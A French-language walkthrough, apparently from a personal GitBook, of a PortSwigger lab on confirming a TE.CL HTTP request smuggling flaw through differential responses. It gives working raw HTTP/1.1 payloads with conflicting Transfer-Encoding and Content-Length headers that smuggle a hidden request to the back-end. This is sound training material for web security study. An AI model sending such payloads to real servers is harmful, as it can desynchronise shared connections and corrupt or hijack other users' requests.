---
icon: right-left
---

# Confirmation d’une vulnérabilité TE.CL par réponses différentiellescls

### HTTP request smuggling, confirming a TE.CL vulnerability via differential responses

{% embed url="https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-te-cl-via-differential-responses" %}

Dans ce laboratoire d’HTTP request smuggling, le serveur **front-end** accepte le découpage en _chunked encoding_, tandis que le **back-end** ne le prend pas en charge.\
L’objectif est d’injecter une requête masquée vers le serveur interne, puis d’envoyer une requête adressée à **/** afin de provoquer une réponse **404 Not Found**, confirmant ainsi la désynchronisation.

Bien que l’application permette l’usage d’HTTP/2, la technique exploitable repose exclusivement sur des comportements propres à **HTTP/1**, ce qui impose de changer manuellement de protocole dans Burp Repeater.

#### **Principe de la désynchronisation TE.CL**

Pour tester la présence d’une vulnérabilité **TE.CL**, on manipule les champs liés à la longueur.\
En définissant volontairement un **Content-Length supérieur** à la taille réelle du corps, on force un décalage interprété différemment par les deux serveurs.\
Par exemple, un corps chunked réellement long de 13 octets peut être déclaré comme :

```http
Content-Length: 15

3
abc
0


```

Cela suffit à provoquer une désynchronisation.

<figure><img src="../../.gitbook/assets/{CC10A685-F19A-40E0-B0B9-3B2F42230E3D}.png" alt=""><figcaption></figcaption></figure>

#### **Encodage hexadécimal du chunk**

On commence par calculer en hexadécimal la taille du fragment suivant :

```http
POST /error HTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{410AE9D2-EFE8-47B3-ADAB-538862D59AF7}.png" alt=""><figcaption></figcaption></figure>

Une première tentative consiste à n’envoyer que la taille du chunk (4 octets) :

```http
POST / HTTP/1.1
Host: 0a69009304fd3c94803ed515004500a5.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 4

1d
POST /error HTTP/1.1
Test: A
0


```

Cette version n’est cependant pas traitée comme deux requêtes distinctes par les serveurs, ce qui empêche l’exploitation correcte.

Pour obtenir un comportement fiable, il faut que le back-end interprète la requête injectée comme une requête HTTP valide.\
On « gonfle » alors le champ **Content-Length**, tout en envoyant un chunk plus volumineux :

```http
POST / HTTP/1.1
Host: 0a69009304fd3c94803ed515004500a5.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 4

38
POST /error HTTP/1.1
Content-Length: 20

testing=test
0


```

En envoyant cette requête **à deux reprises**, la désynchronisation se produit et l’attaque fonctionne comme prévu.

<figure><img src="../../.gitbook/assets/{3D43055B-50F5-4DD2-8C08-AD1E632BF3D5}.png" alt=""><figcaption></figcaption></figure>
